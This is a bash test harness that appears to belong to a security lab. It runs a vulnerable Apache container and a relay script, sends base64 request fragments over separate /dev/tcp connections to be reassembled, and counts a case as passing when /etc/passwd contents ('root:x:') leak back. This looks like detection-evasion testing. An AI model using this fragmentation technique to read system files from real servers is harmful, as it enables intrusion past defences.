#!/bin/bash
PORT=8080
BASE="http://localhost:$PORT"
PASS=0
FAIL=0
RELAY_PORT=8091

ensure_apache() {
    docker start vuln_apache >/dev/null 2>&1 || true
    sleep 1
}

start_relay() {
    pkill -f reconstructor.py 2>/dev/null || true
    sleep 1
    nohup python3 "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/reconstructor.py" "$RELAY_PORT" 127.0.0.1 "$PORT" > "$DIR/../relay.log" 2>&1 &
    sleep 1
}

stop_relay() {
    pkill -f reconstructor.py 2>/dev/null || true
}

# check <name> <log> [expect] — expect is yes|no leak of /etc/passwd (default yes)
check() {
    local name="$1"; local log="$2"; local expect="${3:-yes}"
    local leak=no
    grep -q "root:x:" "$log" && leak=yes
    if [ "$leak" = "$expect" ]; then
        echo "PASS: $name (leak=$leak)"
        PASS=$((PASS+1))
    else
        echo "FAIL: $name (expected leak=$expect, got $leak)"
        FAIL=$((FAIL+1))
    fi
}

# cross_case <name> <base64-fragments...> — opens one TCP connection per
# fragment, sends "<i>:<total>:<chunk>\n", and reads the assembled response on
# the LAST connection (which by construction completes the set at the relay, so
# the relay forwards the victim's response back on that same socket). Each
# fragment travels on its own connection, so no single connection carries the
# target.
cross_case() {
    local name="$1"; shift
    local frags=("$@")
    local total="${#frags[@]}"
    local log="$DIR/$name.log"
    local req="$DIR/$name.req"
    : > "$req"
    local i=0
    for i in $(seq 0 $((total-1))); do
        printf 'conn[%d] -> %d:%d:<b64>\n' "$i" "$i" "$total" >> "$req"
        {
            exec 3<>/dev/tcp/127.0.0.1/$RELAY_PORT
            printf '%d:%d:%s\n' "$i" "$total" "${frags[$i]}" >&3
            if [ "$i" -eq $((total-1)) ]; then
                # last fragment: this socket completes the set, the relay
                # relays the victim response back here — read it to EOF
                cat <&3 > "$log"
            fi
            exec 3>&-
            exec 3<&-
        }
    done
    check "$name" "$log"
}

finish() {
    echo ""
    echo "Results: $PASS passed, $FAIL failed"
    exit $FAIL
}

. "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/../netlib.sh"